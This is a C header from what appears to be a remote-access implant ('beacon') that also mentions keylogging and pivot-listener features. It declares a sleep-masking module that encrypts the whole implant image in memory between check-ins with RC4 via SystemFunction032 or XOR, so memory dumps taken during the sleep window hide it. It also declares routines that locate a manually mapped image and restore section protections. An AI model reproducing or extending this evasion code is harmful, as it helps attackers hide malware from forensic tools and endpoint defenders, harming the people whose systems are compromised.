#ifndef IMPLANT_SLEEP_MASK_H
#define IMPLANT_SLEEP_MASK_H

/*
 * Sleep-time memory encryption (the HALITE_SLEEP_MASK axis, orthogonal to
 * the HALITE_SLEEP_TECH wait primitive).
 *
 * While the beacon waits between check-ins, the WHOLE implant image is
 * encrypted in memory - Havoc-style RC4 via advapi32's SystemFunction032
 * with a fresh random key per sleep, or a cheaper single-byte XOR - so a
 * memory dump taken during the sleep window shows an opaque blob instead
 * of the implant. The wait itself still runs (Sleep / NtDelayExecution /
 * RtlGenSystemSleep); only the beacon thread is in the window, and the
 * engine's own code pages are excluded from the mask (they are the only
 * image code running while it is open).
 *
 * The ROP techniques (sleep_rop.c) carry their own in-chain encryption
 * and do NOT come through here; this module wraps the plain win32/nt/sys
 * waits. The ROP chains move the wait off the beacon thread entirely, so
 * nothing image-resident runs in their window and no exclusion is needed.
 */

#include <windows.h>
#include <stdint.h>

#include "sleep_modes.h" /* SLEEP_MASK_* mode constants (windows.h-free) */

/* Which plain wait primitive the masked wait should run. The ROP
 * techniques encrypt in-chain and never reach sleep_mask_wait. */
typedef enum {
    SLEEP_MASK_TECH_WIN32 = 0,
    SLEEP_MASK_TECH_NT    = 1,
    SLEEP_MASK_TECH_SYS   = 2,
} sleep_mask_tech;

/* Encrypts the implant image around the wait: mask -> wait -> unmask,
 * restoring every section's original protection afterwards. Returns 1
 * when the masked wait ran (the caller must NOT run the plain wait),
 * 0 when it fell back to a plain call - nothing was masked in that
 * case, so the caller should run the plain wait itself.
 *
 * Falls back (returns 0) when: a background thread might be running
 * image code concurrently (pivot listener or keylog session), the image
 * range cannot be discovered, or a required API slot is missing. */
int sleep_mask_wait(int mode, int tech, DWORD ms);

/* 1 when a background thread (pivot listener / keylog session) might be
 * running image code right now - the masked window would then have
 * concurrent readers/writers inside the (encrypted) image. The ROP
 * chains check this too and drop to an unencrypted chain when busy. */
int sleep_mask_busy(void);

/* Locates the running image: exe build -> the module handle; PIC build
 * -> a bounded backward scan for the mapped headers (the manual-map
 * contract keeps them page-aligned at the image base). *base_out is
 * page-aligned; *size_out is SizeOfImage. 0 when not found. */
int sleep_image_locate(uint8_t **base_out, size_t *size_out);

/* One section's restore entry: the per-section VirtualProtect plan the
 * mask engine (and the ROP chains, baked at build time) use to put the
 * image back the way the loader left it. */
typedef struct {
    uintptr_t addr;  /* section VA (image base + VirtualAddress) */
    uint32_t  size;  /* virtual span (VirtualSize, or SizeOfRawData) */
    DWORD     protect; /* protection derived from Characteristics */
} sleep_section_restore;

/* Walks the image's section table and fills up to *max* restore entries
 * (sections beyond the cap are dropped - the whole-image pre-window
 * VirtualProtect still covers them). Returns the entry count, 0 when no
 * section table could be read. */
int sleep_section_plan(uint8_t *base, sleep_section_restore *out, int max);

#endif /* IMPLANT_SLEEP_MASK_H */
